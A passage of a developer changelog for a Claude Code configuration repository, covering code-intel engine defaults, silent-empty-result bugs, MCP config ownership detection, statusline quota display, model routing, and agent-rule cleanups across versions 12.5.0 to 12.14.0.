- **`prereq` rows were self-contradictory** — described as gating everything while joining nothing. As written, topological batch detection would treat them as ordinary roots and could schedule `bun install` alongside the work that needs it. They're now specified as a sequential pre-phase (`Batch 0`) explicitly excluded from batch detection, with no edges drawn.
- **The worked example contradicted its own reading rule** — `token table` and `login form` were called same-column siblings but their labels started at different offsets (26 vs 22). Labels are realigned, and the rule is now precise: an operation's level is the column its *label* sits in, and a line crossing a column without a bracket is routing, not participation.
- **Duplicate dependency truth in `plan-feature`** — per-task `Dependencies`/`Blocks` metadata feeds the batch algorithm and can't simply be deleted, so Phases 4 and 5 now state that it must match the DAG's joins and that the DAG is authoritative on conflict.

A second Codex pass on the fixed diff found two more, also fixed:

- **"The DAG wins on conflict" was unenforceable** — operations carried prose labels while the machine algorithm keys on task IDs, leaving no deterministic mapping between the two. Operations now take an ID prefix (`T-2 token table`) whenever the plan has task metadata. Inputs stay as paths; IDs belong to operations, because operations are the tasks.
- **`plan-feature`'s own execution-plan example violated the new terminal-node rule** — it ended on two parallel unverified tasks (E2E + docs). It now ends on `T-9: typecheck + full test run`, and the skill states that the last batch is always the single verification gate, never a fan-out.

One finding was rejected: that `install-fs.ts` preflight should require `docs/functional-dag.md` explicitly. Preflight deliberately checks `docs/` as a directory plus *representative* files (`src/setup.ts`), and enumerates no individual docs — `architecture-reference.md`, `enhanced-todos.md`, and `thread-types.md` are equally load-bearing and equally unlisted. Special-casing one doc of ~24 would be inconsistent, not safer.

Diagram alignment is machine-verified, not eyeballed: connector columns in the brace example land at 22/40/57/72 with matching `┐├┘` per column, and the boxed-grid variant is a uniform 59 columns wide.

## [12.14.0] — 2026-07-28

An opt-in pinned CLI for `tldr-code` (`github.com/parcadei/tldr-code` v0.4.0, a Rust rewrite of the archived `llm-tldr`, shared by its maintainer after we dropped `llm-tldr` for going stale). Evaluated both halves of it separately, because they disagree.

**The CLI is accurate.** `tldr dead . --lang typescript` against this repo returns `dead_functions: []`, `functions_analyzed: 648` — correct, with or without `--lang`.

**The bundled MCP server (`tldr-mcp`) is not — it was rejected.** Pointed at the same repo, it reports live, actively-called symbols (`getCalls`, `getContext` in `src/codemap/callgraph.ts`) as hard `dead_functions`, with `line: 0`. It also returns `status: ok` and `total_functions: 0` on a wrong `language` value — the exact silent-wrong-answer shape v12.9.0 moved the default engine away from. `tldr-mcp` is therefore never installed and never registered as a code-intel engine: `src/lib/code-intel-engine.ts`'s `ENGINES` registry and `DEFAULT_ENGINE_ID` are untouched, `native-ts` stays the MCP engine.

**New — `src/lib/pinned-tools.ts`.** A second pinned-binary installer, separate from `engine-pin.ts`/`code-intel-engine.ts`, for standalone CLI tools that are never MCP engines. Same security posture as the engine pin (checksum is the boundary; a mismatch deletes the download and throws, a missing checksum or network failure fails soft) with two differences the engine pin doesn't need to handle: the release asset is a `.tar.xz` archive, checksum-verified before extraction, and only the `tldr` binary is lifted out of it — `tldr-mcp` and `tldr-daemon` are deliberately left in the deleted staging dir, never written to disk. Asset naming uses Rust target triples, which don't match `platformKey()`, so the descriptor carries its own explicit `platformKey → {triple, sha256}` map for all four supported platforms.

**Opt-in, not automatic.** Nothing downloads on a plain `setup.sh` run. `CC_PINNED_TOOLS=tldr-code bash setup.sh` installs it to `~/.claude/code-intel/tldr-code/0.4.0/tldr`; a failed install warns and does not abort the rest of setup.

Two more measured caveats now documented everywhere the CLI is referenced (`agents/deslopper.md`, `skills/nuclear-review/SKILL.md`, `agents/security-reviewer.md`, `docs/tldr-cheatsheet.md`):

- **It exits 0 even on errors** — `Error: Path not found` and `unrecognized subcommand` both exit 0. Never trust the exit code; the caller has to check that stdout parses as JSON and that `functions_analyzed > 0`. A non-JSON stdout or `functions_analyzed: 0` means the scan did not run, and must be reported as "scan unavailable" — never as "no dead code".
- **`semantic` is not compiled into the prebuilt binary** (`unrecognized subcommand 'semantic'`). Only `search` (BM25, lexical, not embedding-based) exists. Every doc/agent reference to `tldr semantic` is replaced with `tldr search`.
- **`vuln` misclassifies vulnerability types.** It found a real taint flow but labelled an `execSync` command injection `sql_injection`/CWE-89. `taint_flow` location is trustworthy; `vuln_type`, `cwe_id`, and `remediation` are not.

`dead_functions` from the CLI is advisory only in `deslopper` and `nuclear-review` regardless of the accuracy measurement above — both agents auto-remove code on the strength of a dead-code pass, so every candidate is still confirmed with `Grep` before removal.

## [12.13.0] — 2026-07-27

The statusline's `⚡` quota chip is back everywhere except Programa.

Hiding it was right for one terminal and wrong for every other. Programa's sidebar shows the same 5h numbers persistently, so a chip on every prompt was the same fact twice in the more crowded of the two surfaces — but the suppression was unconditional, so iTerm, Terminal.app and ssh sessions got no quota signal at all. The chip now renders unless `PROGRAMA_SURFACE_ID` is set.

`formatTimeToReset` came back with a fix rather than as-is. The old implementation was a bare `Date.parse(iso)`, and `resets_at` is Unix epoch **seconds** on current Claude Code builds — `Date.parse("1785190200")` is `NaN`, so restoring it verbatim would have shipped a chip whose `↻2h15m` suffix was permanently missing. It now reads a number-or-numeric-string as epoch seconds and keeps `Date.parse` for the ISO strings older builds emitted.

The cache write stays ungated. `writeRateLimitsCache` runs inside Programa too — that file is what the sidebar and `quota-steer.ts` both read, and statusline is what keeps it fresh between sessions, since `session-start.ts` only refreshes it on launch and resume. Gating the write alongside the display would have left the sidebar showing whatever the last session start happened to capture.

New `tests/statusline-quota.test.ts` (10 tests) spawns the hook with a sandboxed `HOME`, so fixture numbers never reach the real `~/.claude/tmp/rate-limits.json`. It covers the gate both ways, the empty-variable edge, four `resets_at` shapes, and asserts the cache write happens in **both** branches — that last one is the regression that would silently stale Programa's sidebar.

## [12.12.0] — 2026-07-27

Closes the limit v12.11.0 documented: `mcp_written` now records cc-settings' definition of **every** managed MCP server, not just the engine-managed `tldr`.

The sentinel's job is to let a later install recognize yesterday's output as its own. It only ever did that for `tldr`, so for every other managed server the only recognizable shapes were the ones the *current* code generates. That made a server's definition effectively immutable in practice: change `figma`'s URL, and the entry the previous install wrote matches nothing, reads as a user hand-edit, is preserved — and the new URL never lands on that machine again. The failure is silent, and it compounds, since each subsequent change orphans another shape.

`installSettings` now returns the team MCP block it installed and `writeVersionSentinel` stamps it whole. Three properties this preserves, each with a test:

- an entry equal to what we shipped **last** time is replaced by what we ship **now**
- without the record (a pre-12.12.0 sentinel) the same entry is still preserved — the old behaviour, pinned so the improvement is legible
- an entry matching **neither** the old nor the new shipped definition is a genuine hand-edit and still wins

What gets recorded is deliberately **our** definition, not what ended up on disk. Where a user's copy shadowed ours, disk holds theirs — echoing that would make the next install recognize their customization as our stale output and clobber it. Remembering what we shipped is the safe direction: an entry equal to it is unambiguously ours to replace.

Light installs still record nothing, for the reason they always did — they remove the managed servers, so claiming authorship of entries this run did not write would let a later install misread a user's own entry as our output.

**`settings.json` gets the same test.** Cross-model review caught that the above fixes `~/.claude.json` only. `settings.json` carries its own copy of the MCP block and had no stale-output detection *at all* — so a definition cc-settings wrote on an older version read as a user customization there and was preserved indefinitely, even while `~/.claude.json` was being updated correctly. That is not hypothetical: it is exactly how a pre-v12.8.1 `tldr` entry survived every reinstall on a real machine, printing "Preserving your customization" each time, until it was deleted by hand. `resolveMcpServers` now runs `isStaleCcOutput` before deciding a shared server diverged, and the prior record is threaded through `mergeSettingsWithMcpPreservation`. A genuine customization still wins in both destinations.

1004 tests pass (up from 997).

## [12.11.0] — 2026-07-27

Ownership of an MCP server was decided by comparing definitions byte-for-byte. That comparison counted documentation-only keys, so cosmetic residue could permanently transfer ownership of a server away from cc-settings — silently, and with no way to see it had happened.

**1. Annotation keys no longer decide ownership.** `_status`, `_comment`, `_description` and friends are ignored by Claude Code, and the settings composer stopped emitting them — but installs predating that strip wrote them inline into `~/.claude.json`, where they persist. An entry carrying one compared unequal to the team entry, so `isStaleCcOutput` classified it a hand-edit, the merge preserved it, and **every subsequent update to that server silently stopped landing**. Comparison now runs on functional fields only (`functionalKey`), so such an entry is recognized and refreshed. A genuine customization — different `command`, `args`, `url`, `headers` — still differs and is still preserved.

Observed on a real install: `figma` and `chrome-devtools` differed from the team entry in `_comment` and `_status` and nothing else. Both were pinned. After the fix both refresh and the residue is dropped, while a `context7` pointed at the hosted HTTP endpoint with a user API key stays untouched.

The stripped set is a closed list (`_comment`, `_description`, `_usage`, `_contextCost`, `_status`) rather than a `_`-prefix test — an unknown `_`-prefixed field could be a Claude Code extension we don't model yet, so it still counts as a divergence and is still preserved. `serverInstructions` is functional and is never stripped.

**Known limit, unchanged by this release.** Recovery only reaches entries that are *functionally* identical to ours. If a non-engine server's shipped definition later changes (say `figma`'s URL) and a machine holds the old value, that entry still differs on a real field, is still read as a user customization, and the new value will not land there. `mcp_written` closes this for engine-managed servers by recording what was actually written; extending it to every managed server is the general fix and is not done here.

**2. The summary distinguishes shipping a server from running our definition of it.** It previously grouped servers by reading `_status` back off `~/.claude.json` — a key nothing we write carries, so the grouping was driven entirely by pre-strip residue. `figma` and `chrome-devtools` happened to still have it and were labelled correctly by accident; `tldr` and `context7` did not and were reported to the user as "user-added". Classification now derives from `config/20-mcp.json`'s server names, the only authority on ours-vs-theirs. The dead `optional` bucket is gone (nothing ever set it) and `core` is relabelled `cc-settings`.

Servers whose local copy shadows ours are now marked `(your copy is in use — cc-settings' version not applied)`. That distinction is what makes defect 1 visible instead of silent.

**3. The divergence notice names what diverged.** `Preserving your customization of N shared MCP server(s)` listed names only. It now lists the differing fields per server, and when the *only* difference is `serverInstructions` while `command`/`args` match, it says outright that this is usually a stale entry from an older cc-settings and points at the fix — that shape is almost never a deliberate customization.

**Documentation caught up with the v12.9.0 engine flip.** Seven files still presented `llm-tldr` as the default and advertised `semantic`/`dead`/`diagnostics` as available capabilities; a stock install was being told to `pipx install llm-tldr` for a server that needs nothing. `docs/tldr-cheatsheet.md` is rewritten around `native-ts`, with the CLI/daemon/index material demoted to the opt-in section, and `skills/tldr/SKILL.md`'s quick-reference marks the seven tools that return `unsupported-by-native-engine`.

Three corrections in that pass came from cross-model review, each verified against source:

- **Exporting `CC_CODE_INTEL_ENGINE` is not sufficient to switch engines.** The `tldr` entry in `~/.claude.json` is written at install time, so a shell-only export leaves the hooks on one engine and the MCP server on the other. Every selection instruction now says to re-run `setup.sh` with the variable set.
- `mcp-configs/recommended.json` claimed the installer rewrites its `command`/`args`. Nothing in `src/` reads that file — it is reference-only, and it shows the llm-tldr shape. Now labelled as such.
- `extract` returns `{ file, symbols }` — names, kinds, lines, signatures — not source bodies, so it is not a substitute for `Read`.

The "17 languages" claim is dropped throughout; no source in this repo supports the number and upstream contradicts it.

Also: the rule-file dedup sweep finished (`performance.md`, `react-perf.md`, `style.md`, `ui-skills.md`). The two perf files turned out to barely overlap, so that is the end of the sweep rather than the middle of it.

994 tests pass (up from 976).

## [12.10.1] — 2026-07-27

Caught while verifying v12.10.0 on a real install: the migration rule fired on installs it shouldn't have. A v12.10.0 install that resolved the default *implicitly* omitted `engine_explicit` entirely, so the next install couldn't distinguish "we stamped this implicitly" from "this sentinel predates the field" — and the legacy inference then marked it explicit, re-pinning the very default it was supposed to leave free.

`engineExplicit` is now three-state (`true` / `false` / `null` for absent) and `engine_explicit` is always written. Absence now means exactly one thing — stamped before v12.10.0 — which is the only case where intent is inferred from the engine id.

Verified on a real install from a legacy sentinel: two consecutive installs both land `engine: native-ts, engine_explicit: false`, and the `tldr` MCP entry stays on the native engine. Idempotent, and still free to follow a future default change.

## [12.10.0] — 2026-07-27

v12.9.0 changed the default engine to `native-ts`. It reached nobody. This release makes it actually apply, and fixes the same class of bug in two more places.

Three defects, all instances of *an empty or stale result being indistinguishable from a correct one*:

**1. The install sentinel pinned the engine forever.** `resolveEngine` honoured `~/.claude/.cc-settings-version`'s `engine` field identically whether it came from a deliberate `CC_CODE_INTEL_ENGINE` opt-in or was merely stamped as the default at first-install time — and every install re-stamped whatever it had just read. Once any value landed, `DEFAULT_ENGINE_ID` became unreachable. `SentinelInfo` gains `engineExplicit` (from a new `engine_explicit` field, defaulting `false`), and `resolveEngine` now returns `{ engine, explicit }`, honouring the sentinel only on an explicit choice.

Legacy sentinels are migrated asymmetrically, and deliberately: one holding `llm-tldr` is ambiguous (it was the default then) and is treated as implicit, so the flip reaches it; one holding *any other* engine could only have come from an explicit opt-in, so it is preserved. That asymmetry is what stops an existing `native-ts` user from being silently downgraded.

**2. The stale-detector was blind to its own history.** `isStaleCcOutput` decided "cc-settings' prior output" vs "genuine user hand-edit" by rebuilding candidates from the *live* `ENGINES` registry — so the moment a descriptor's `serverInstructions` text was edited, the previous install's output stopped matching and was misclassified as a hand-edit, then won the merge. This is why v12.8.1's fix never landed on any existing machine either. The sentinel now records `mcp_written` — an exact echo of what was written — and `isStaleCcOutput` accepts it as an additional match branch. A real hand-edit still differs from that snapshot and is still preserved; `mcp_written` is recorded on full installs only, since a light install removes the managed server.

**3. Our own engine returned empty on a missing argument.** Calling native-ts's `impact` with a misnamed argument returned `{"symbol":"","references":[]}` — identical in shape to "this symbol has no callers." Five tools whose required symbol/target had no fallback (`extract`, `imports`, `importers`, `context`, `impact`) now return a structured `missing-required-argument` error naming the accepted keys. An unknown or mistyped `CC_CODE_INTEL_ENGINE` likewise no longer records itself as an explicit choice, which would have pinned a typo's fallback permanently.

Verified end-to-end across all four resolution paths:

| sentinel state | resolves to |
|---|---|
| legacy implicit `llm-tldr` | `native-ts`, implicit — flip applies |
| legacy opt-in `native-ts` | `native-ts`, **explicit** — opt-in preserved |
| explicit `llm-tldr` | `llm-tldr`, explicit — honoured |
| typo in env var | `native-ts`, implicit — not pinned |

976 tests pass (up from 964). Note for anyone whose install predates this: the sentinel migration runs on your next install, but the previously-written `~/.claude.json` entry is only replaced once `mcp_written` exists to recognise it — so a machine carrying stale output from before v12.10.0 may need the `tldr` entry removed by hand once.

## [12.9.0] — 2026-07-27

**The default code-intel engine is now `native-ts`.** v12.8.1 fixed the *instructions* around llm-tldr's python-defaulting `language` parameter; this changes the default so the trap isn't there to step into.

The measured argument, same three queries, ground truth verified against grep:

| query | llm-tldr (as shipped) | native-ts |
|---|---|---|
| `impact resolveEngine` (5 callers) | `{"status":"ok","callers":[]}` | exact |
| `importers hook-runtime` (23) | `[]` | 23 |
| "delegation tool-call threshold" | ranked 3 unrelated symbols | n/a — refuses |

native-ts implements `structure`, `tree`, `extract`, `arch`, `imports`, `importers`, `calls`, `context`, `impact`, `change_impact`. It returns `unsupported-by-native-engine` for `semantic`, `dead`, `diagnostics`, `slice`, `cfg`, `dfg`, and `search`.

That refusal is the point. A tool that says "I did not run" is strictly better than one that says `{"status":"ok"}` and means nothing — the second gets a live symbol deleted.

**Changed:**
- `src/lib/code-intel-engine.ts` — `DEFAULT_ENGINE_ID = "native-ts"`; native-ts `serverInstructions` now state that `unsupported-by-native-engine` means the analysis did not run and must not be reported as a clean result.
- `agents/deslopper.md`, `docs/deslopper-team-mode.md`, `skills/nuclear-review/SKILL.md` — the dead-code passes now fail loudly. An `unsupported` response is reported as "scan unavailable", never as "no dead code found", and a zero-caller `impact` must be confirmed with `Grep` before anything is deleted.
- `skills/tldr/SKILL.md` — rewritten around the new default, with llm-tldr documented as the opt-in for non-TS/JS repos.

**Trade-off, stated plainly:** native-ts is TypeScript/JavaScript only. On a Rust, Python, or Go repo, select llm-tldr explicitly (`CC_CODE_INTEL_ENGINE=llm-tldr`) *and* pass `language` on every call. It is archived upstream, so that is now a deliberate choice rather than a default anyone falls into. No capability was actually lost in the flip: the tools native-ts refuses were the ones returning empty results on TS anyway.

## [12.8.1] — 2026-07-27

A head-to-head evaluation of code-intel engines (prompted by upstream `llm-tldr` being archived on 2026-07-13) turned up a live defect in our own configuration: **the `tldr` MCP tools were returning confident empty answers on every TypeScript repo.**

The `language` parameter does not auto-detect. It defaults to `python`. On a TS codebase the tools return `{"status": "ok", ...}` with an empty result rather than an error, so a wrong answer is indistinguishable from a true negative:

- `mcp__tldr__impact` on `resolveEngine` (5 real callers) → `{"status":"ok","callers":[]}`
- `mcp__tldr__structure` on `src/lib/` (30+ TS files) → `{"language":"python","files":[]}`
- `mcp__tldr__importers` on `hook-runtime` (23 real importers) → `[]`
- `mcp__tldr__dead` → `total_functions: 0, dead_percentage: 0.0`

Worse, our config actively caused this. `skills/tldr/SKILL.md` said "**Do NOT hardcode `language` param** — auto-detection handles 17 languages" and the MCP `serverInstructions` said "auto-detection is preferred." Agents followed that instruction into a silent wrong answer, on the tool they were told to run *before refactoring*.

**Fixed — `skills/tldr/SKILL.md`, `config/20-mcp.json`, `src/lib/code-intel-engine.ts`:**
- Every "auto-detected" claim replaced with an explicit instruction to pass `language`.
- `serverInstructions` now states the `python` default and warns that an empty result is not evidence of no match.
- CRITICAL RULES reordered — the language rule is now first, because it invalidates the rest when broken. The old rules 2 and 3 ("ALWAYS use `tldr impact`", "ALWAYS use `tldr semantic`") named the two tools that expose no `language` parameter at all and are therefore unusable on non-Python code; both now carry a cross-check-with-Grep instruction instead.

No engine switch. `native-ts` answered the same queries correctly and `impact` is one of the tools it implements, but it returns `unsupported-by-native-engine` for `semantic`, `dead`, `diagnostics`, `slice`, `cfg`, `dfg`, and `search` — that trade is a separate decision, not a defect fix.

## [12.8.0] — 2026-07-27

Realigned the config against Anthropic's ["new rules of context engineering for Claude 5 generation models"](https://claude.com/blog/the-new-rules-of-context-engineering-for-claude-5-generation-models). Anthropic removed over 80% of Claude Code's own system prompt for Opus 5 and Fable 5 with no measured performance loss; the same audit here found four outright contradictions between always-loaded files, a routing policy that existed as both static prose and a live hook injection, and 160 lines of `deslopper` team-mode workflow loading on every invocation to serve a mode that only fires at 100+ files.

Conflicting instructions are the expensive failure — they force the model to arbitrate between two rules instead of following one.

**Fixed — contradictions between always-loaded files:**
- Delegation threshold read "10+ tool calls" in `CLAUDE-FULL.md` while `tool-cadence` enforced 12. The doc now cites `CC_PARALLELMAX_THRESHOLD` as the single source.
- `AGENTS.md` prescribed a two-section PR template "only"; `rules/git.md` prescribes three, led by "What this does". `AGENTS.md` defers.
- `AGENTS.md` "5+ files → get approval" contradicted the Autonomy Contract. Now: state the plan, don't ask permission for reversible in-scope work.
- `skills/lighthouse` and `skills/plan-feature` disagreed on Core Web Vitals in both directions (2.5s vs 3s LCP, 200ms vs 100ms INP). `plan-feature` corrected to Google's thresholds.

**Fixed — instructions stated at more than one level:**
- Codex routing policy lived in `CLAUDE-FULL.md` prose *and* in the `codex-verify` SessionStart injection. The prose was the stale copy, loading even when the bridge was down. The hook is now the single source; the doc keeps a pointer.
- `delegation-detector` re-taught a rule already in the always-loaded context. It now reports the breadth signal and stops.
- One fallback paragraph was copy-pasted across `fix`, `refactor`, `verify`, `ship`, and `nuclear-review/references`; `ship` also stated the AI-attribution rule twice in one file.

**Changed — progressive disclosure:**
- `agents/deslopper.md` 504 → 347. Team Mode coordinator workflow, scanner prompts, and merge protocol moved to the new `docs/deslopper-team-mode.md`, read only when the Mode Selection table calls for a fan-out.
- `agents/maestro.md` 335 → 175. Removed the orchestration ASCII flowchart, the CORRECT/INCORRECT spawning example, and three pseudocode patterns, all of which restated the Core Principles and Thread Orchestration table directly above them.
- `AGENTS.md` lost the Next.js project-structure tree, which was wrong for every non-Next repo including this one. Tech Stack is now scoped as the web-client default rather than a universal assumption.

**Kept deliberately:**
- `AGENTS.md` retains its Coding Standards despite overlapping `rules/` and `profiles/` — Codex, Cursor, and Copilot read only `AGENTS.md`, so deduplicating there would drop the standards for those tools.
- WCAG thresholds are restated in `skills/qa` and `skills/design-tokens` because both fork without `Read` and cannot follow a pointer. `rules/accessibility.md` is the canonical copy and now carries the full set (AAA, non-text 3:1, touch-target spacing) it was missing.
- The Action-First Output rules stay. The guidance targets rules a model would get right by judgment; output shaping is a stated preference, which is not inferable.

Cross-model review over three rounds caught six issues, four of them introduced by the deduplication itself — most sharply, a spawn-failure fallback moved into the agent definition that failed to spawn.

## [12.7.3] — 2026-07-24

Running `bun test` fired real macOS notifications — "auto-update blocked — repo path does not match the enrolled path" and friends. Nothing was wrong: the suite spawns the auto-update script and deliberately drives its blocked-path and skipped-dirty branches to prove those guards hold, and each one reached the real notifier. Anyone running the tests got alarming desktop alerts about failures that only happened inside a temp-dir fixture.

**Fixed — `src/scripts/notify.ts`:**
- New `notificationsSuppressed()` guard at the top of `sendNotification`, muting under `NODE_ENV=test` or `CI=true`. `bun test` sets `NODE_ENV` and the harnesses spawn children with the parent env, so the flag reaches spawned scripts without any test-file changes.
- `CI === "true"` exactly, matching `src/lib/schedule.ts` — a truthiness check would read `CI="false"` as CI. Caught by cross-model review.
- `tests/scripts-smoke.test.ts` pins both flags, including the `CI="false"` case.

## [12.7.2] — 2026-07-24

The nightly auto-update had been reporting success while doing nothing. It only re-ran the installer when `git pull` brought down new commits, so once the repo sat ahead of `~/.claude` — a local commit, or a manual pull never followed by `setup.sh` — there was nothing to pull, and the job logged "already up to date" and stopped. The installed version drifted further behind every day while the log insisted everything was current. On the maintainer's machine that meant five consecutive clean-looking runs against a stale install.

**Fixed — `src/scripts/auto-update.ts`:**
- The `before === after` early return now also requires `!stale`, where stale comes from `computeDrift(installedVersion, readPackagedVersion(repoPath))`. Both helpers already backed the statusline drift nudge; the job simply wasn't consulting them. Any drift between the repo and the install now heals on the next run.
- The setup-triggering log line distinguishes its two causes — `pulled <before> -> <after>` versus `no new commits, but installed vX is behind packaged vY`.

Note: the job still skips entirely on a dirty cc-settings tree. That is deliberate (never clobber WIP), but on a repo you actively develop in it means a scheduled run during uncommitted work does nothing.

## [12.7.1] — 2026-07-24

Action-first's closing rule was being satisfied the wrong way. "End with ONE concrete next action" got read as *name* an action, so turns ended on "Want me to implement the fix and file it as an issue?" — for work already inside the scope the user granted, where the answer is always yes. The round-trip bought nothing but a turn.

**Changed — `CLAUDE-FULL.md` "Action-First Output":**
- "End with ONE concrete next action" → **"Do the next action, don't offer it."** If the next step is in scope and reversible, take it and report; naming an action is not the same as ending with one. Close with what you did, what it means, what's still open.
- New rule: **only end on a question when the decision is genuinely the user's** — irreversible, outward-facing, or two paths leading to materially different work — and then as a real choice with a recommendation, not as permission to continue.
- "Suppress tangents" no longer routes second findings into a question. A second finding gets one line stating it and your call; if it's in scope and cheap, do it.
- Pre-send check gains: if the last line is a question, ask whether you could have just done it — if yes, delete the question, do the thing, report.

**Changed — `CLAUDE-FULL.md` Autonomy Contract:**
- New pre-approved entry: **fixing a defect you surfaced while doing work the user asked for.** Finding and reporting it is half the job; "want me to fix it?" is the other half billed back to the user.
- The pre-approved list is now explicitly a **floor, not a whitelist** — absence from it doesn't imply "ask." The test is reversibility and scope; only the "Always ask" list is a hard stop.

**Fixed:**
- `.claude-plugin/plugin.json`: stale `opus-4.8` keyword → `opus-5` (missed in the v12.7.0 model-routing sweep; keywords aren't schema-checked, so no linter caught it).
- `biome.json`: `$schema` synced `2.5.0` → `2.5.4`, silencing a config-version info block printed on every `bun run lint`.
- `.tldr/cache/call_graph.json` untracked — a build artifact committed before `.tldr/` was gitignored (gitignore doesn't untrack).

**Files changed:**
- `CLAUDE-FULL.md`
- `.claude-plugin/plugin.json`
- `biome.json`
- `src/setup.ts`

## [12.7.0] — 2026-07-24

Model routing moved from the `opus[1m]` interim to **Claude Opus 5** (`claude-opus-5`), released 2026-07-24. Opus 5 lands near Fable 5's frontier quality at half the price ($5/$25 vs $10/$50 per MTok) and runs the full 1M context natively on Max — the `[1m]` pin required for Opus 4.8 is now a no-op, so it's dropped everywhere. Requires Claude Code **v2.1.219+**.

**Changed:**
- `config/10-core.json`: composed default `model` moved `opus[1m]` → `claude-opus-5`.
- `agents/maestro.md`, `agents/planner.md`: pin moved `opus[1m]` → `claude-opus-5`.
- `agents/security-reviewer.md`: pin moved `opus` → `claude-opus-5`.
- `docs/agent-models.md`, `docs/frontmatter-reference.md`, `docs/profiles.md`, `MANUAL.md`, `CLAUDE-FULL.md`: narrative reframed from "interim top tier while Fable 5 is suspended" to "Opus 5 is the committed top tier"; Fable 5 documented as generally available but 2× the price, so rarely worth it over Opus 5 for this work.

**Unchanged on purpose:** the Sonnet-5 workhorse split (`implementer`, `explore`, `tester`, `scaffolder`, `deslopper`, `reviewer`, `codex-verifier` stay `sonnet`; `CLAUDE_CODE_SUBAGENT_MODEL` stays `sonnet`); `fable` remains a valid model alias/advisor tier.

**Files changed:**
- `config/10-core.json`
- `agents/maestro.md`
- `agents/planner.md`
- `agents/security-reviewer.md`
- `docs/agent-models.md`
- `docs/frontmatter-reference.md`
- `docs/profiles.md`
- `MANUAL.md`
- `CLAUDE-FULL.md`
- `src/setup.ts`
- `.claude-plugin/plugin.json`
- `CHANGELOG.md`

## [12.6.0] — 2026-07-22

Upstream sync with Claude Code v2.1.216–v2.1.217. One behavioral change ships to installs: v2.1.217 stops subagents from spawning nested subagents by default, which would have silently broken `maestro` and `deslopper` orchestration — cc-settings now sets `CLAUDE_CODE_MAX_SUBAGENT_SPAWN_DEPTH=2` to keep their fan-out working.

**Adopted:**
- `CLAUDE_CODE_MAX_SUBAGENT_SPAWN_DEPTH=2` shipped in `config/10-core.json` (v2.1.217). Subagents no longer spawn nested subagents by default upstream; `maestro` and `deslopper` are subagents that fan out via the Agent tool, so without a depth override their orchestration dies silently. Documented in the env table and `docs/agent-models.md`.
- `CLAUDE_CODE_MAX_CONCURRENT_SUBAGENTS` tracked in the manifest + env table (v2.1.217). Default cap of 20 concurrently-running subagents; excess spawns queue. Relevant context for wide fan-out patterns, default left as-is.
- `emojiCompletionEnabled` added to `src/schemas/settings.ts` + manifest + settings table (v2.1.217). Emoji shortcode autocomplete in the prompt input; boolean toggle.
- `sandbox.filesystem.disabled` added to the Sandbox schema + sandbox docs table (v2.1.216). Skips filesystem isolation while keeping network egress control.
- `FORCE_HYPERLINK` tracked in the manifest + env table (v2.1.217). Footer PR badges are now forced hyperlinks over ssh/tmux; `0` opts out.

**Deletions / Native-now-redundant:** none — both releases were otherwise bug fixes and upstream UX with no cc-settings surface (MCP output memory leak, quadratic message-normalization slowdown, worktree git-redirection hardening, `/ultrareview` and `/code-review ultra` error-message improvements, bundled dataviz skill update).

**Files changed:**
- `src/schemas/settings.ts`, `schemas/settings.schema.json`
- `config/10-core.json`
- `upstream/claude-code-manifest.json`, `upstream/codex-manifest.json`
- `docs/settings-reference.md`
- `docs/agent-models.md`
- `src/setup.ts`
- `CHANGELOG.md`

## [12.5.1] — 2026-07-20

Action-first shaping extended from responses-to-the-user to ghostwritten outbound text. The Voice section in `CLAUDE-FULL.md` now covers Slack messages (first line carries the ask or the news, one topic per message, named owner + deadline when something is needed, link out for detail); `rules/git.md` gains an action-first block under "Signal, not spam" (description as TL;DR, numbered review order for large diffs, bounded test-plan items, 5-item cap) and a new "Issue descriptions" subsection (observed effect first, numbered one-action repro steps, one issue per problem); the `/project` issue template points at it. Substance lives in `rules/git.md` for PR/issue bodies and in the Voice section for Slack, with cross-references instead of duplication — both files are always-loaded, so restating either in the other would double the context cost.

## [12.5.0] — 2026-07-20

Three-part release from a single audit-driven session: the nuclear-review whole-codebase remediation, the `adhd` divergent-ideation skill, and the always-on action-first output style.

Action-first output style — the 10 response-shaping rules from [ayghri/i-have-adhd](https://github.com/ayghri/i-have-adhd) (MIT), integrated as an always-on `CLAUDE-FULL.md` section rather than a 40th skill: lead with the next action, number multi-step work, restate state each turn, concrete time estimates, visible wins, matter-of-fact errors, 5-item list cap, no preamble/recap/closers — plus the upstream override cases (explain-mode, destructive-action confirmation, debug-spiral circuit breaker, ambiguity) and pre-send check. Renamed from the upstream "i-have-adhd" to avoid trigger-space collision with the unrelated `adhd` ideation skill; condensed ~120 lines to ~40 for per-session context cost. Surfaced in MANUAL.md's Guardrails list. A follow-up dedup sweep removed the per-skill style prose the global section supersedes — seven passages across `plan-ceo-review`, `strategist`, `explore`, `nuclear-review` now reference the global rules instead of restating them (scan covered all 39 skills; borderline hits like template-field "concise"/"brief" modifiers were deliberately left — they're field sizing, not style duplication).

New skill: `adhd` — parallel divergent ideation, ported from [UditAkhourii/adhd](https://github.com/UditAkhourii/adhd) (MIT), following the nuclear-review/freeze port pattern (adapt the SKILL.md, no npm dependency). Five isolated generator agents under distinct cognitive frames diverge in parallel; a critic pass scores (novelty/viability/fit), clusters, flags traps, and deepens the top 3. cc-settings adaptations: a sibling-routing section (`/adhd` generates the option space, `/oracle` compare weighs known options, `/plan-ceo-review` challenges the premise), quota-doctrine model notes (generators ride the Sonnet subagent pool; synthesis stays on the session model), and the upstream CLI section replaced with attribution. Skill count 38 → 39 (`ACTIVE_SKILLS`, MANUAL table + prose, CLAUDE.md / CLAUDE-FULL.md ledgers, README).

Nuclear-review remediation — all 17 findings from the 2026-07-20 whole-codebase maintainability audit (`docs/audits/nuclear-review-2026-07-20.md`), landed as one behavior-preserving consolidation pass. 936 tests pass; typecheck, Biome, `lint:skills`, and `schemas:check` all green.

**Deleted / restructured:**
- `buildInstallPlan` + `InstallStep` removed from `src/setup.ts` (N1) — the JSDoc claimed three consumers; the call graph had one, and only its light-profile prune branch did real work. That computation now lives in `src/lib/light-profile.ts` as `lightProfilePruneTargets()`.
- The fs-mutation install phases (backup / clean / copy, ~260 lines) extracted from `src/setup.ts` into the new `src/lib/install-fs.ts` (N9), following the existing `install-cmds.ts` / `install-display.ts` pattern; `setup.ts` drops to ~600 lines of orchestration.
- `createBackup` and `cleanOldConfig` now derive from one shared `MANAGED_TOP_LEVEL_PATHS` list (N4) — closing the H7-class drift vector where the backup and wipe sets were maintained by hand in two places.
- `frontmatter-validate.ts` now reuses `lintAgentsDir`/`lintSkillsDir`/`lintProfilesDir` for discovery instead of its own `WALK_SPECS` walker (N5, ~60 lines deleted; install-time behavior unchanged).
